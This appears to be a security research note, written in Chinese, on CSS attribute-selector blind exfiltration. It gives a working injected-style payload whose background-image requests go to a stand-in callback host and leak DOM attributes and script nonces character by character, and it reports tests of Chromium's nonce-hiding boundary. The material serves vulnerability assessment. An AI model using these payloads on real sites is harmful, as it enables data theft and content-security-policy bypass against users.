# CSS 属性选择器盲读 DOM 属性 + nonce-hiding 边界

## 适用前提
- 目标页存在可控 HTML 注入点（innerHTML/dangerouslySetInnerHTML），可插入 `<style>`。
- CSP 的 style-src（或回落 default-src）含 'unsafe-inline'；img-src（或回落 default-src）放行 `https:`（用于 background-image 回连）。

## 核心 payload（逐字符盲读）
为每个 probe 分配**独立元素**，避免同一元素上多条 background-image 级联互相覆盖（这是最容易踩的坑）：

```html
<i id="p0"></i><i id="p1"></i>...
<style>
#p0,#p1,...{position:fixed!important;left:0!important;top:0!important;width:2px!important;height:2px!important;opacity:0.01!important;display:block!important}
html:has(meta[name="viewport"]) #p0{background-image:url("https://cb.example.test/hit/POS_meta")}
html[data-theme^="l"] #p1{background-image:url("https://cb.example.test/hit/POS_theme_l")}
html:has(script[nonce^="A"]) #p2{background-image:url("https://cb.example.test/hit/nonce_c0_A")}
/* 每个候选字符一条规则、一个独立元素 */
</style>
```
- 用 `html:has(...)`/`html[...]` 可读 head 中元素与 html/body 属性（script/meta/link 默认 display:none，直接给它们设 background 不会发请求，必须用 :has() 把条件挂到会渲染的元素上）。
- `[attr^="x"]` 前缀逐位推进即可盲取整个值；每个未知位 = 65 请求（base64 字母表）。
- 回连主机用 --host-resolver-rules 映射到本地自签 HTTPS，或用任意自控域名。

## 关键边界：Chromium nonce-hiding（实测，Chromium 159/Playwright 1.65）
- CSP 由 **HTTP 响应头** 下发且含 nonce 时：`script[nonce]` 属性存在但值被清空 → `getAttribute('nonce')===""`；CSS 里 `[nonce]`、`[nonce=""]` 命中，**真值/前缀全不命中**。nonce 不可读。
- CSP 由 `<meta http-equiv="Content-Security-Policy">` 下发、或无 CSP 时：`getAttribute('nonce')` 返回真值，CSS 属性选择器**能读到真实 nonce**（本地 data:URL 与 meta-CSP 两条件均命中）。
- 因此判断 nonce 可读性前必须先看 CSP 是 header 还是 meta 下发；真实站点普遍走 header → nonce 不可读。
- 复核方法：用 `element.nonce`（IDL 属性）拿到真值，再对真值前缀做 CSS 探测，同时用已知属性（data-theme/class/lang/meta）做阳性对照。

## 阴性判据（何以为证）
- nonce 首字符 65 字符盲扫 0 命中，且同装置对 data-tvpx/data-theme 只命中真值首字符 → 可判定 nonce 不可读（不是装置失效）。
- 同时全量扫描属性确认 nonce 片段未出现在其它可读属性上。

## 会话/秘密属性侧
- 该技术能读任意可见 DOM 属性（href、class、data-*、hidden input value、meta content）。
- 若登录用户的用户名/uid/布局 id 被写进 DOM 属性，可被逐字符读出；但 www 实际无此类属性（~170 bundle 静态 grep 无写入），故无可冒用会话的秘密属性。
- 唯一可读会话信号：`html[class*=is-authenticated]` 登录态 oracle（弱指纹，非凭据）。